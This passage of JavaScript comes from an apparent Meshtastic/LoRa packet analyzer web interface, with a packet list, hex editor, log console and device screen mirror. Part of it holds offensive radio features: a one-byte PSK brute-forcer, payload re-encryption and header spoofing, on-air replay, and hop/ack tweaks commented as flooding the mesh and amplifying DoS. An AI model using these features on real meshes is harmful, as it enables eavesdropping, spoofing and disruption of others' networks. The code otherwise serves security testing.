  loadHistory();                  // pull RF history over HTTP (WS is live-only now)
  setInterval(pollStatus, 1500);  // top-bar battery / TX-RX / GPS indicators
  pollStatus();
}

// --- sidebar: filtered + scroll-virtualized packet list ----------------------
const vp = state({ top: 0, h: 400 });
const sideW = state({ w: parseInt(localStorage.getItem("hm-sidew"), 10) || 360 }); // resizable
// Togglable packet-list columns (persisted). Hidden via a reactive class so it
// works without re-rendering the virtualized rows.
const COLS = ["ts", "dir", "node", "type", "chan", "rssi"];
// Resolve a header channel-hash byte to a configured channel name, else "0xNN".
const chanName = (h) => {
  const c = store.channels.find((x) => (x.hash & 0xff) === (h & 0xff));
  return c && c.name ? c.name : "0x" + hx(h, 2);
};
const loadCols = () => { const d = { ts: true, dir: true, node: true, type: true, rssi: true }; try { return { ...d, ...(JSON.parse(localStorage.getItem("hm-cols")) || {}) }; } catch { return d; } };
const cols = state(loadCols());
const saveCols = () => { try { localStorage.setItem("hm-cols", JSON.stringify(cols)); } catch { /* quota */ } };
const colHid = (k) => (cols[k] ? "" : " hidden");
// Drag handle between sidebar and main; persists the width.
function resizer() {
  return el("div", {
    class: "resizer",
    onmousedown: (e) => {
      e.preventDefault();
      const startX = e.clientX, startW = sideW.w;
      const move = (ev) => (sideW.w = Math.max(180, Math.min(window.innerWidth - 160, startW + (ev.clientX - startX))));
      const up = () => {
        document.removeEventListener("mousemove", move);
        document.removeEventListener("mouseup", up);
        localStorage.setItem("hm-sidew", String(sideW.w));
      };
      document.addEventListener("mousemove", move);
      document.addEventListener("mouseup", up);
    },
  });
}
const winFirst = () => Math.max(0, Math.floor(vp.top / rowH()) - OVERSCAN);
const winCount = () => Math.ceil((vp.h || 400) / rowH()) + OVERSCAN * 2;

function packetRow(p) {
  return el(
    "div",
    {
      class: () => "packet" + (p.id === ui.selectedId ? " sel" : "") + (p.imported ? " imported" : ""),
      onclick: () => (ui.selectedId = p.id),
    },
    [
      el("span", { class: () => "pk-ts" + colHid("ts") }, p.at ? new Date(p.at).toLocaleTimeString() : ""),
      el("span", { class: () => "pk-dir dir-" + (DIR[p.direction] || "x") + colHid("dir") }, DIR[p.direction] || "?"),
      el("span", { class: () => "pk-node" + colHid("node") }, () => (p.hdr.ok ? nodeLabel(p.hdr.from) : "?")),
      el("span", { class: () => "pk-type" + colHid("type") }, () => {
        const pn = portnumOf(p);
        return pn ? pn.replace("_APP", "") : dec[p.id] ? "enc" : "…";
      }),
      el("span", { class: () => "pk-chan" + colHid("chan") }, () => (p.hdr.ok ? chanName(p.hdr.channel) : "")),
      el("span", { class: () => "pk-rssi" + colHid("rssi") }, p.rssi + "dBm"),
    ]
  );
}

function sidebar() {
  return el("div", { class: "sidebar", style: () => "width:" + sideW.w + "px" }, [
    el("div", { class: "pane-head" }, [
      el("span", {}, () => `pkts ${view.list.length}/${ui.packets.length}`),
      el("span", { class: "coltoggle" }, COLS.map((k) =>
        el("button", { class: () => "btn xs" + (cols[k] ? " on" : ""), onclick: () => { cols[k] = !cols[k]; saveCols(); } }, k))),
      el("button", { class: "btn", onclick: openImportModal }, "import"),
    ]),
    el("div", { class: "filterbar" }, [
      // direction: RX/TX (fixed set, not SELECT DISTINCT).
      el("select", { class: "filt", value: () => ui.filterDir, onchange: (e) => (ui.filterDir = e.target.value) }, [
        el("option", { value: "" }, "dir…"),
        el("option", { value: "1" }, "RX"),
        el("option", { value: "2" }, "TX"),
      ]),
      // SELECT DISTINCT: options are values seen decode, not counts.
      el("select", { class: "filt", value: () => ui.filterFrom, onchange: (e) => (ui.filterFrom = e.target.value) }, () => [
        el("option", { value: "" }, "node…"),
        ...Object.keys(seen.nodes).map((n) => el("option", { value: n }, nodeName(n))),
      ]),
      el("select", { class: "filt", value: () => ui.filterType, onchange: (e) => (ui.filterType = e.target.value) }, () => [
        el("option", { value: "" }, "type…"),
        ...Object.keys(seen.portnums).map((pn) => el("option", { value: pn }, pn.replace("_APP", ""))),
      ]),
      // channel dropdown — matches on the header hash byte. Options = channels
      // configured in Settings (named) PLUS any hash actually seen on-air but not
      // configured (SELECT DISTINCT, like the node/type filters) so an unknown
      // observed channel is still filterable.
      el("select", { class: "filt", value: () => ui.filterChannel, onchange: (e) => (ui.filterChannel = e.target.value) }, () => {
        const opts = [el("option", { value: "" }, "channel…")];
        const named = new Set();
        for (const c of store.channels) { opts.push(el("option", { value: String(c.hash) }, (c.name || "?") + " (0x" + hx(c.hash, 2) + ")")); named.add(c.hash); }
        for (const h of Object.keys(seen.channels).map(Number)) if (!named.has(h)) opts.push(el("option", { value: String(h) }, "0x" + hx(h, 2)));
        return opts;
      }),
      el("input", { class: "filt", placeholder: "search", bind: [ui, "filterQ"] }),
    ]),
    el(
      "div",
      {
        class: "packet-list",
        onscroll: (e) => {
          vp.top = e.target.scrollTop;
          vp.h = e.target.clientHeight;
        },
      },
      [
        // top spacer + window start share winFirst() -> rows align with scroll.
        when(() => !ui.packets.length, () =>
          el("p", { class: "empty", style: "padding:.7rem" }, "no packets heard yet — check region/preset match (Settings)")),
        el("div", { style: () => `height:${winFirst() * rowH()}px` }),
        list(
          () => view.list.slice(winFirst(), winFirst() + winCount()),
          (p) => p.id,
          packetRow
        ),
        el("div", {
          style: () => {
            const shown = Math.min(winCount(), Math.max(0, view.list.length - winFirst()));
            return `height:${Math.max(0, view.list.length - winFirst() - shown) * rowH()}px`;
          },
        }),
      ]
    ),
  ]);
}

// --- tool: packet analyzer (editable in place) -------------------------------
// The RF-wrapper preview IS the editor: the hex box on top and every header
// field are inputs that write back to one working buffer (editor.hex), two-way.
// A TX button replays the edited bytes verbatim. editor.hex is seeded from the
// selected packet; editing id/from re-runs the live decrypt below.
effect(() => { const p = selected(); if (p) editor.hex = bytesToHex(p.payload); });

// Live decode of the working buffer against the keyring. Editing id/from
// changes the AES nonce, so the decode re-runs. Token-guarded so a stale async
// decrypt can't clobber a newer edit (the keyGen pattern from the packet list).
// The matched key is kept in editDec.r.key so the re-encrypt paths (nonce-field
// writes, JSON payload edit) round-trip under the SAME key the packet came in on.
const editDec = state({ r: null, json: "" });
let editGen = 0;
effect(() => {
  const b = editorBytes();
  const keys = keyring();
  const d = dissect(b);
  if (!d.ok) { editDec.r = { mode: "runt" }; editDec.json = ""; return; }
  const id = hv(d, "id"), from = hv(d, "from");
  const gen = ++editGen;
  (async () => {
    let fallback = null;
    for (const key of keys) {
      let plain;
      try { plain = await decrypt(d.encrypted, { id, from }, key); }
      catch { continue; } // malformed key entry — skip it
      if (gen !== editGen) return;
      let r;
      try {
        const data = decodeData(plain, true); // decode once; base64 bytes round-trip through JSON
        r = { mode: "schema", data, json: JSON.stringify(data, null, 2), hidden: hiddenFields(plain, data.portnum) };
      } catch {
        try { r = { mode: "raw", data: decodeRaw(plain), json: "" }; }
        catch { r = { mode: "bytes", plain, json: "" }; }
      }
      if (!fallback) fallback = r;
      if (isMatch(r)) { editDec.r = { ...r, key }; editDec.json = r.json; return; }
    }
    const r = fallback || { mode: "enc", json: "" }; // "enc" = no key decrypted at all
    editDec.r = r;
    editDec.json = r.json;
  })();
});

// Edit the decoded payload as JSON -> re-encode protobuf -> re-encrypt with the
// current header's id/from + channel key -> splice back over the packet payload.
async function applyPayloadJson(str) {
  const b = editorBytes();
  const d = dissect(b);
  if (!d.ok) { editor.status = "no header"; return; }
  let obj;
  try { obj = JSON.parse(str); } catch { editor.status = "bad JSON"; return; }
  let plain;
  try { plain = encodeData(obj); } catch (e) { editor.status = "encode: " + e.message; return; }
  try {
    const ct = await encrypt(plain, { id: hv(d, "id"), from: hv(d, "from") }, (editDec.r && editDec.r.key) || ui.key);
    const nb = new Uint8Array(16 + ct.length);
    nb.set(b.slice(0, 16));
    nb.set(ct, 16);
    editor.hex = bytesToHex(nb);
    editor.status = "re-encrypted ✓";
  } catch (e) { editor.status = "encrypt: " + (e.message || e); }
  setTimeout(() => (editor.status = ""), 2500);
}

// --- 1-byte PSK bruteforce -----------------------------------------------------
// Meshtastic's shorthand PSK is a single byte (the "key index": "AQ==" = 0x01)
// expanded into the default 16-byte key — so an unknown channel key is only
// 255 candidates. Sweep them all; a hit is a decrypt whose plaintext parses as
// a Data message with a KNOWN portnum (garbage CTR output won't survive that).
const bf = state({ running: false, msg: "" });
async function bruteforceKey() {
  if (bf.running) return;
  const d = dissect(editorBytes());
  if (!d.ok) { editor.status = "no header"; return; }
  const id = hv(d, "id"), from = hv(d, "from");
  bf.running = true;
  bf.msg = "scanning…";
  const hits = [];
  for (let k = 1; k <= 255; k++) { // 0 is invalid (channelKey throws)
    try {
      const plain = await decrypt(d.encrypted, { id, from }, btoa(String.fromCharCode(k)));
      const data = decodeData(plain);
      // enums:String gives a NAME for known portnums, a bare number otherwise —
      // accept only real names (UNKNOWN_APP = absent/garbage portnum field).
      if (typeof data.portnum === "string" && data.portnum !== "UNKNOWN_APP") hits.push(k);
    } catch { /* wrong key — garbage protobuf */ }
  }
  bf.running = false;
  if (!hits.length) { bf.msg = "no 1-byte key found"; return; }
  ui.key = btoa(String.fromCharCode(hits[0])); // adopt it: everything re-decodes
  bf.msg = `key byte 0x${hx(hits[0], 2)} ✓` + (hits.length > 1 ? ` (${hits.length} candidates: ${hits.map((k) => "0x" + hx(k, 2)).join(" ")})` : "");
}

function analyzerTab() {
  return el("div", { class: "analyzer" }, () => {
    const b = editorBytes();
    if (!b.length) return el("p", { class: "empty" }, "select a packet to inspect / edit");
    const d = dissect(b);
    return el("div", {}, [
      el("div", { class: "ana-head" }, [
        el("div", { class: "section-title" }, "RF WRAPPER — editable"),
        el("button", { class: "btn", onclick: copyHex }, "copy"),
        el("button", { class: "btn del", onclick: deletePacket }, "delete"),
        el("button", { class: "btn", onclick: maxHops }, "max hops"),
        el("button", { class: "btn", onclick: forceWantAck }, "want-ack"),
        el("button", { class: "btn go", onclick: replayTx }, "TX"),
        el("span", { class: () => "blast-stat" + (editor.status.includes("✓") ? " on" : "") }, () => editor.status),
      ]),
      // hex on top — two-way with the fields (onchange = commit, so no focus loss)
      el("textarea", {
        class: "hexedit", rows: "2", spellcheck: "false", value: editor.hex,
        onchange: (e) => { const nb = hexToBytes(e.target.value); if (nb) editor.hex = bytesToHex(nb); else editor.status = "bad hex"; },
      }),
      d.ok
        ? el("div", {}, [hexView(d.bytes, d.header), editableFields(d)])
        : el("p", { class: "warn" }, d.reason + " — need ≥16 B"),
      el("div", { class: "section-title" }, "MESHTASTIC DATA"),
      el("div", { class: "keyrow" }, [
        el("span", { class: "keylbl", title: "tried first; every keyring key follows" }, "default key"),
        el("input", { class: () => "keyin" + (keyErr() ? " bad" : ""), spellcheck: "false", bind: [ui, "key"] }),
        el("span", { class: "warn" }, () => keyErr()),
      ]),
      el("div", { class: "keyrow" }, [
        el("button", { class: "btn", title: "try all 255 one-byte PSKs (key index 0x01-0xFF) against this packet", onclick: bruteforceKey }, "bruteforce 1-byte key"),
        el("span", { class: "dim" }, () => bf.msg),
      ]),
      el("div", {}, () => editDecView()),
    ]);
  });
}

// Header fields as inputs — each maps back to its byte offset via writeField.
// onchange (commit), not oninput, so editing doesn't re-render mid-type.
function editableFields(d) {
  const f = (n) => d.header.find((x) => x.name === n);
  // Read a little-endian field live from the working buffer so inputs stay
  // reactive (qrp reuses input nodes across re-render — a snapshot value would
  // never re-apply, so e.g. "max hops" wouldn't show in the fields).
  const fieldLE = (off, len) => { const b = editorBytes(); let v = 0; for (let i = len - 1; i >= 0; i--) v = v * 256 + (b[off + i] || 0); return v >>> 0; };
  // `write` defaults to the plain byte writer; id/from use writeNonceField so
  // the payload is re-encrypted under the new nonce instead of breaking.
  const u = (name, len, cls, write = writeField, rnd = false) => {
    const off = f(name).off;
    const input = el("input", {
      class: "fedit", style: rnd ? "flex:1;min-width:0" : undefined, spellcheck: "false",
      value: () => "0x" + hx(fieldLE(off, len), len * 2),
      onchange: (e) => { const v = numFromHex(e.target.value); if (v !== null) write(off, len, v); },
    });
    // randomize the field (id/from) on one line with the input — write()
    // re-encrypts under the new nonce, recalculating the packet for resend.
    const cell = rnd
      ? el("div", { style: "display:flex;gap:.35rem;align-items:center" }, [
          input,
          el("button", {
            class: "btn", style: "padding:0 .45rem;flex:none",
            title: "randomize + re-encrypt", onclick: () => write(f(name).off, len, (Math.random() * 0x100000000) >>> 0),
          }, "🎲"),
        ])
      : input;
    return el("tr", { class: cls }, [
      el("td", { class: "f-off" }, "@" + f(name).off),
      el("td", { class: "f-name" }, name),
      el("td", { class: "f-val" }, [cell]),
    ]);
  };
  const bit = (label, mask, shift) => el("tr", { class: "bitrow" }, [
    el("td", { class: "f-off" }, ""),
    el("td", { class: "f-name" }, "· " + label),
    el("td", { class: "f-val" }, [el("input", {
      class: "fedit sm", spellcheck: "false", value: () => String(((editorBytes()[12] || 0) & mask) >> shift),
      onchange: (e) => writeFlagBits(mask, shift, numDec(e.target.value)),
    })]),
  ]);
  return el("table", { class: "fields" }, [el("tbody", {}, [
    u("to", 4, "f-f0"), u("from", 4, "f-f1", writeNonceField), u("id", 4, "f-f2", writeNonceField, true),
    el("tr", { class: "f-f3" }, [
      el("td", { class: "f-off" }, "@12"), el("td", { class: "f-name" }, "flags"),
      el("td", { class: "f-val" }, () => { const fl = editorBytes()[12] || 0; return "0x" + hx(fl, 2) + " · 0b" + fl.toString(2).padStart(8, "0"); }),
    ]),
    bit("hopLimit", 0x07, 0), bit("wantAck", 0x08, 3), bit("viaMqtt", 0x10, 4), bit("hopStart", 0xe0, 5),
    u("channel", 1, "f-f4"), u("nextHop", 1, "f-f5"), u("relayNode", 1, "f-f0"),
  ])]);
}

function editDecView() {
  const r = editDec.r;
  if (!r) return el("p", { class: "dim" }, "decrypting…");
  if (r.mode === "runt") return el("p", { class: "dim" }, "runt — no payload");
  if (r.mode === "enc") return el("p", { class: "warn" }, "encrypted — no matching key");
  if (r.mode === "bytes")
    return el("div", {}, [el("p", { class: "dim" }, "raw plaintext:"), jsonTree(r.plain)]);
  return el("div", {}, [
    el("div", { class: "badge badge-" + r.mode }, (r.mode === "schema" ? "schema" : "schema-less") + (r.key && keyName(r.key) ? " · key: " + keyName(r.key) : "")),
    jsonTree(r.data),
    // hidden fields: protobuf decoders silently skip fields the schema doesn't
    // declare (forward compat) — that's a covert channel, so SURFACE them.
    r.hidden && r.hidden.length
      ? el("div", {}, [
          el("div", { class: "section-title" }, "HIDDEN FIELDS (not in schema — dropped by all standard decoders)"),
          ...r.hidden.map((h) =>
            el("div", { class: "keyrow" }, [
              el("span", { class: "keylbl" }, `field ${h.field} (wire ${h.wire})`),
              el("span", { class: "dim" }, h.hex ? h.hex + (h.text && h.text.trim() ? `  "${h.text}"` : "") : `varint ${h.num}`),
            ])
          ),
        ])
      : null,
    // schema frames are re-encodable: edit the JSON -> re-encode + re-encrypt.
    r.mode === "schema"
      ? el("div", {}, [
          el("div", { class: "keylbl", style: "margin-top:.6rem" }, "edit payload (JSON) → re-encode + re-encrypt"),
          el("textarea", { class: "hexedit payedit", rows: "8", spellcheck: "false", value: editDec.json, onchange: (e) => applyPayloadJson(e.target.value) }),
        ])
      : el("p", { class: "dim" }, "schema-less — edit raw bytes in the hex box above"),
  ]);
}

// TX the (edited) working buffer verbatim — the device transmits it as-is.
async function replayTx() {
  const bytes = editorBytes();
  if (!bytes.length) { editor.status = "empty"; return; }
  if (bytes.length > 256) { editor.status = "too long (>256 B)"; return; }
  if (!confirm("Replay this packet on-air?\nThe device transmits the bytes verbatim. Only on a mesh you are authorized to test.")) return;
  try {
    await api.tx(bytes);
    editor.status = `sent ${bytes.length} B ✓`;
  } catch (e) {
    editor.status = "tx failed: " + (e && e.status ? e.status : e);
  }
  setTimeout(() => (editor.status = ""), 2500);
}

// Max out hop_limit + hop_start (flags @12) — replays then flood the whole mesh.
function maxHops() {
  writeFlagBits(0x07, 0, 7);
  writeFlagBits(0xe0, 5, 7);
  editor.status = "hops maxed";
}
// Toggle want_ack (header flag, no key needed) — forces replies, amplifies DoS.
function forceWantAck() {
  const on = !((editorBytes()[12] >> 3) & 1);
  writeFlagBits(0x08, 3, on ? 1 : 0);
  editor.status = on ? "want_ack ON" : "want_ack off";
}

// Remove the selected packet from the list + derived state; select the newest
// remaining (or clear the editor if none left).
function deletePacket() {
  const id = ui.selectedId;
  if (id == null) return;
  ui.packets = ui.packets.filter((p) => p.id !== id);
  byId.delete(id);
  if (dec[id]) delete dec[id];
  const rest = ui.packets;
  ui.selectedId = rest.length ? rest[rest.length - 1].id : null;
  if (ui.selectedId == null) editor.hex = "";
}

function copyHex() {
  const text = editorBytes().length ? bytesToHex(editorBytes()) : "";
  const done = () => { editor.status = "copied ✓"; setTimeout(() => (editor.status = ""), 1500); };
  if (navigator.clipboard && navigator.clipboard.writeText) { navigator.clipboard.writeText(text).then(done, () => (editor.status = "copy failed")); return; }
  // insecure-context (plain http) fallback: navigator.clipboard is unavailable
  try {
    const ta = document.createElement("textarea");
    ta.value = text; ta.style.position = "fixed"; ta.style.opacity = "0";
    document.body.appendChild(ta); ta.focus(); ta.select();
    document.execCommand("copy"); document.body.removeChild(ta); done();
  } catch { editor.status = "copy failed"; }
}

const SAMPLE_HEX = "FFFFFFFF6DE3CE51EDCAC8AD631F006D24566D2A6F94A1D91DAD";

// Import a hex packet — works with zero packets (reachable from the sidebar).
// Modal via qrp behaviors (portal + trapFocus + dismissable); built with scoped()
// because it's opened from a click handler (no ambient owner scope otherwise).
function openImportModal() {
  const m = state({ hex: "", err: "" });
  let close;
  const doImport = () => {
    const b = hexToBytes(m.hex);
    if (!b || !b.length) { m.err = "empty / bad hex"; return; }
    const p = addFrame({ direction: 1, timestampMs: 0, payload: b, rssi: 0, snr: 0, frequency: 0, preset: 0 }, { at: Date.now(), imported: true });
    ui.selectedId = p.id;   // seed effect loads it into the editor
    ui.tab = "analyzer";
    close();
  };
  const { value: dialog, dispose } = scoped(() =>
    el("div", { class: "modal-back" }, [
      el("div", { class: "modal", role: "dialog", "aria-label": "import packet hex" }, [
        el("div", { class: "section-title" }, "IMPORT PACKET HEX"),
        el("textarea", { class: "hexedit", rows: "4", spellcheck: "false", placeholder: "paste packet hex — spaces / 0x / newlines ok", bind: [m, "hex"] }),
        el("div", { class: "keyrow" }, [
          el("button", { class: "btn", onclick: () => { m.hex = SAMPLE_HEX; m.err = ""; } }, "load sample"),
          el("span", { class: "warn" }, () => m.err),
        ]),
        el("div", { class: "keyrow" }, [
          el("button", { class: "btn go", onclick: doImport }, "import"),
          el("button", { class: "btn", onclick: () => close() }, "cancel"),
        ]),
      ]),
    ])
  );
  const rm = portal(dialog);
  const panel = dialog.querySelector(".modal");
  const undoTrap = trapFocus(panel);
  const undoDismiss = dismissable(panel, () => close(), { escape: true, outside: true });
  close = () => { undoDismiss(); undoTrap(); dispose(); rm(); };
}

// --- tool: log (devtools-style console) --------------------------------------
const LOGLVL = { 0: "log-info", 1: "log-warn", 2: "log-err" };
const LOGTAG = { 0: "INFO", 1: "WARN", 2: "ERR" };
function fmtLogTime(l) {
  if (l.epoch > 0) return new Date(l.epoch * 1000).toLocaleTimeString();
  return "+" + (l.ms / 1000).toFixed(1) + "s"; // no RTC (Heltec): show uptime
}
function logLine(l) {
  return el("div", { class: "logline " + (LOGLVL[l.lvl] || "log-info") }, [
    el("span", { class: "log-ts" }, fmtLogTime(l)),
    el("span", { class: "log-lvl" }, LOGTAG[l.lvl] || "INFO"),
    el("span", { class: "log-msg" }, l.text),
  ]);
}
function logTab() {
  // keyed list: only the new line is created per message (not the whole console)
  return el("div", { class: "console" }, [
    when(() => !ui.logs.length, () =>
      el("div", { class: "logline" }, el("span", { class: "log-msg dim" }, "no log lines yet — device logs stream in here"))),
    list(() => ui.logs.slice(-250), (l) => l.id, logLine),
  ]);
}
// keep the console pinned to the newest line — only while the log tab is open
effect(() => {
  ui.logs.length;
  if (typeof document === "undefined" || ui.tab !== "log") return;
  const c = document.querySelector(".console");
  if (c) c.scrollTop = c.scrollHeight;
});

// --- tool: screen mirror -----------------------------------------------------
// Polls /api/screen (full-res RLE16-compressed RGB565, dims in X-Width/X-Height)
// and paints it to a canvas at ~5fps. Headless devices answer 404 -> note.
// RLE takes the ~150KB raw frame to a few KB (flat UI fills), so transfer is
// sub-100ms and the poll interval — not the wire — sets the rate; self-paced so
// it can't pile up. (Server also supports ?half=1 for a 4x-smaller downscaled
// frame, unused here — full res looks sharp and RLE keeps it cheap.)
// RLE16: token MSB set = run of (t&0x7f)+1 copies of the next LE uint16 pixel;
// clear = (t)+1 literal LE uint16 pixels follow.
function rle16Decode(buf, npix) {
  const out = new Uint16Array(npix);
  let o = 0;
  for (let i = 0; i < buf.length && o < npix;) {
    const t = buf[i++];
    if (t & 0x80) {
      const n = (t & 0x7f) + 1, v = buf[i] | (buf[i + 1] << 8);
      i += 2;
      out.fill(v, o, o + n);
      o += n;
    } else {
      const n = t + 1;
      for (let k = 0; k < n && o < npix; k++, o++, i += 2) out[o] = buf[i] | (buf[i + 1] << 8);
    }
  }
  return out;
}
const scr = state({ err: false, stale: false });
let screenCv = null;  // canvas of the currently rendered tab (null once torn down)
// Remote "touchscreen": a click on the mirror maps back to device-frame pixels
// (undo the CSS upscale via the element's rendered rect) and POSTs a tap; the
// device replays it as a synthetic pointer click on the on-screen UI.
function screenClick(e) {
  const cv = screenCv;
  if (!cv) return;
  const r = cv.getBoundingClientRect();
  if (!r.width || !r.height) return;
  const x = Math.round((e.clientX - r.left) * cv.width / r.width);
  const y = Math.round((e.clientY - r.top) * cv.height / r.height);
  const cx = Math.max(0, Math.min(cv.width - 1, x)), cy = Math.max(0, Math.min(cv.height - 1, y));
  Promise.resolve(api.screenTap(cx, cy)).catch(() => {});  // HTTP POST or serial cmd
}
// Browser keys -> device keypad while the screen tab is focused. Arrows/Tab go
// as verbatim LVGL keycodes (raw=); printable/Enter/Backspace/Esc go as keymap
// bytes (c=) the device translates exactly like a physical press.
const LV = { PREV: 11, NEXT: 9, LEFT: 20, RIGHT: 19 };  // LVGL v8 lv_key_t
function screenKey(e) {
  if (ui.tab !== "screen" || !screenCv) return;
  const k = e.key;
  let code, raw = false;
  if (k === "ArrowUp") { code = LV.PREV; raw = true; }
  else if (k === "ArrowDown") { code = LV.NEXT; raw = true; }
  else if (k === "ArrowLeft") { code = LV.LEFT; raw = true; }
  else if (k === "ArrowRight") { code = LV.RIGHT; raw = true; }
  else if (k === "Tab") { code = LV.NEXT; raw = true; }
  else if (k === "Enter") code = 13;
  else if (k === "Backspace") code = 8;
  else if (k === "Escape") code = 27;
  else if (k.length === 1) code = k.charCodeAt(0);
  else return;
  e.preventDefault();
  Promise.resolve(api.screenKey(code, raw)).catch(() => {});  // HTTP POST or serial cmd
}
// Mouse/trackpad scroll over the mirror -> device navigation, the same PREV/NEXT
// the arrow keys and the on-device encoder wheel send (LVGL moves focus and scrolls
// the view to it). Accumulate delta so a notch/flick maps to a sensible step count;
// normalize line/page delta modes; cap per-event so a hard flick can't runaway.
let scrWheelAcc = 0;
function screenWheel(e) {
  if (ui.tab !== "screen" || !screenCv) return;
  e.preventDefault();  // don't scroll the page
  const dy = e.deltaMode === 1 ? e.deltaY * 16 : e.deltaMode === 2 ? e.deltaY * 320 : e.deltaY;
  scrWheelAcc += dy;
  const STEP = 50;  // px of scroll per nav step
  for (let n = 0; Math.abs(scrWheelAcc) >= STEP && n < 8; n++) {
    const down = scrWheelAcc > 0;
    scrWheelAcc += down ? -STEP : STEP;
    Promise.resolve(api.screenKey(down ? LV.NEXT : LV.PREV, true)).catch(() => {});  // HTTP or serial
  }
}
function screenTab() {
  screenCv = el("canvas", {
    class: () => "screenview" + (scr.stale ? " stale" : ""), width: 320, height: 240,
    style: "image-rendering:pixelated;width:100%;max-width:640px;border:1px solid var(--sel);background:#000;cursor:pointer;touch-action:none",
    onclick: screenClick,
    onwheel: screenWheel,
  });
  return el("div", {}, [
    el("div", { class: "section-title" }, "DEVICE SCREEN — live, ~5 fps · click to tap, scroll to navigate, keys drive it"),
    screenCv,
    el("div", { class: "hint" }, () => (scr.err ? "no screen on this device" : scr.stale ? "⚠ stale — device unreachable, showing the last frame" : "")),
  ]);
}
// The fetch loop lives at module scope (no per-tab timer to leak): it just
// no-ops unless the screen tab is open. Self-paced: a new fetch only starts
// once the previous one finished, so slow frames can't pile up.
// Paint one decoded RLE16 frame (dims + compressed bytes) onto the canvas. Shared
// by the HTTP fetch path and the serial onScreen callback.
function paintScreenFrame(w, h, rleBytes) {
  if (!screenCv || !w || !h) return;
  const raw = rle16Decode(rleBytes, w * h);
  scr.err = false;
  if (screenCv.width !== w) screenCv.width = w;
  if (screenCv.height !== h) screenCv.height = h;
  const img = new ImageData(w, h);
  const d = img.data;
  for (let i = 0, o = 0; i < raw.length; i++, o += 4) {
    const v = raw[i];
    d[o] = ((v >> 11) & 31) * 255 / 31;
    d[o + 1] = ((v >> 5) & 63) * 255 / 63;
    d[o + 2] = (v & 31) * 255 / 31;
    d[o + 3] = 255;
  }
  screenCv.getContext("2d").putImageData(img, 0, 0);
}
let scrBusy = false;
let scrFail = 0;  // consecutive fetch failures -> mark the last frame stale
if (typeof document !== "undefined") {
  window.addEventListener("keydown", screenKey);  // drives the device on the screen tab
  setInterval(async () => {
    if (ui.tab !== "screen" || !screenCv || scrBusy) return;
    scrBusy = true;
    try {
      if (conn.serial) {
        api.requestScreen(false);  // serial: device replies with a frame -> paintScreenFrame (onScreen)
        return;
      }
      const res = await fetch("/api/screen");
      if (!res.ok) { scr.err = true; scrFail = 0; scr.stale = false; return; }
      const w = +res.headers.get("X-Width") || 0, h = +res.headers.get("X-Height") || 0;
      const body = new Uint8Array(await res.arrayBuffer());
      paintScreenFrame(w, h, body);
      scrFail = 0;
      scr.stale = false;
    } catch { if (++scrFail >= 5) scr.stale = true; /* device unreachable: keep the last frame, flagged */ }
    finally { scrBusy = false; }
  }, 200);
}

// --- tool: settings (radio presets + WiFi) -----------------------------------
// Index order must match the C tables in include/presets.h.
const REGIONS = ["EU_868", "EU_433", "US", "ANZ", "CN", "JP", "IN"];
const MODEMS = ["LongFast", "LongSlow", "MediumSlow", "MediumFast", "ShortSlow", "ShortFast", "ShortTurbo"];

// Shared save-with-status feedback (saveWifi's "saved ✓ (applying…)" pattern,
// generalized): flash "saved ✓", and surface a failure as text instead of an
// unhandled rejection. sv doubles as the KEYS/CHANNELS inline error line.
const sv = state({ radio: "", keys: "", channels: "" });
async function saveWithStatus(k, fn) {
  try { await fn(); sv[k] = "saved ✓"; setTimeout(() => { sv[k] = ""; }, 2000); }
  catch (e) { sv[k] = "save failed: " + (e && e.message ? e.message : e); }
}
async function saveRadio() {
  await saveWithStatus("radio", () => api.setConfig({ region: ui.region | 0, modem: ui.modem | 0 }));
}
async function saveWifi() {
  net.err = "";
  try {
    await api.setWifi({
      mode: net.mode, ap_ssid: net.ap_ssid, ap_pass: net.ap_pass,
      sta_ssid: net.sta_ssid, sta_pass: net.sta_pass,
    });
    net.saved = true;
    setTimeout(() => (net.saved = false), 2000);
  } catch (e) { net.err = "save failed: " + (e && e.message ? e.message : e); }
}
// WiFi scan: poll /api/wifi/scan until it returns networks. A generation counter
// guards the async completion so a newer scan (or navigating away) can't get
// clobbered by a stale poll resolving late (keyGen pattern — see SHARP-EDGES).
let scanGen = 0;
function scanWifi() {
  if (conn.serial) { net.scanErr = "scan not available over USB — WiFi only"; return; } // serial scanWifi() is an empty stub
  const gen = ++scanGen;
  net.scanning = true;
  net.scanDone = false;
  net.scanErr = "";
  net.scanResults = [];
  const poll = () => {
    if (gen !== scanGen) return; // superseded
    api.scanWifi().then((res) => {
      if (gen !== scanGen) return;
      if (res && res.scanning) {
        setTimeout(poll, 1000);
        return;
      }
      const found = (res && res.networks) || [];
      net.scanResults = found.slice().sort((a, b) => b.rssi - a.rssi); // new array = reactive
      net.scanning = false;
      net.scanDone = true;
    }).catch(() => {
      if (gen === scanGen) { net.scanning = false; net.scanErr = "scan failed"; }
    });
  };
  poll();
}
// immutable list edits so a reassign re-renders (and never orphans a bound input)
// immutable update of element i in store[arr] (reassign re-renders; never orphans a bound input)
const updAt = (arr, i, patch) => (store[arr] = store[arr].map((x, j) => (j === i ? { ...x, ...patch } : x)));
const saveKeys = () => saveWithStatus("keys", () => api.setKeys({ keys: store.keys.map((k) => ({ id: k.id, name: k.name, psk: k.psk })) }));
const saveChannels = () => saveWithStatus("channels", () => api.setChannels({ channels: store.channels.map((c) => ({ name: c.name, hash: c.hash, key_id: c.key_id })) }));

function statusGrid() {
  const rows = [
    ["state", net.st_state || "—"],
    ["STA IP", net.st_ip || "—"],
    ["SSID", net.st_ssid || "—"],
    ["RSSI", net.rssi ? net.rssi + " dBm" : "—"],
    ["AP IP", net.ap_ip || "—"],
    ["gateway", net.gw || "—"],
    ["DNS", net.dns || "—"],
  ];
  return el("div", { class: "netgrid" }, rows.flatMap(([k, v]) => [
    el("div", { class: "ng-k" }, k),
    el("div", { class: "ng-v" }, v),
  ]));
}

function keysSection() {
  return el("div", {}, () => [
    ...store.keys.map((k, i) => el("div", { class: "keyrow" }, [
      el("input", { class: "keyin nm", maxlength: "15", spellcheck: "false", value: k.name, placeholder: "name", onchange: (e) => updAt("keys", i, { name: e.target.value }) }),
      el("input", { class: "keyin", maxlength: "44", spellcheck: "false", value: b64enc(k.psk), placeholder: "PSK base64 (AQ==)", onchange: (e) => {
        try { updAt("keys", i, { psk: parseKeyB64(e.target.value) }); sv.keys = ""; }
        catch (err) { sv.keys = err.message; } // reject visibly — only 1/16/32-byte keys are legal
      } }),
      el("span", { class: "dim" }, "#" + k.id),
      el("button", { class: "btn", onclick: () => (store.keys = store.keys.filter((_, j) => j !== i)) }, "✕"),
    ])),
    el("div", { class: "keyrow" }, [
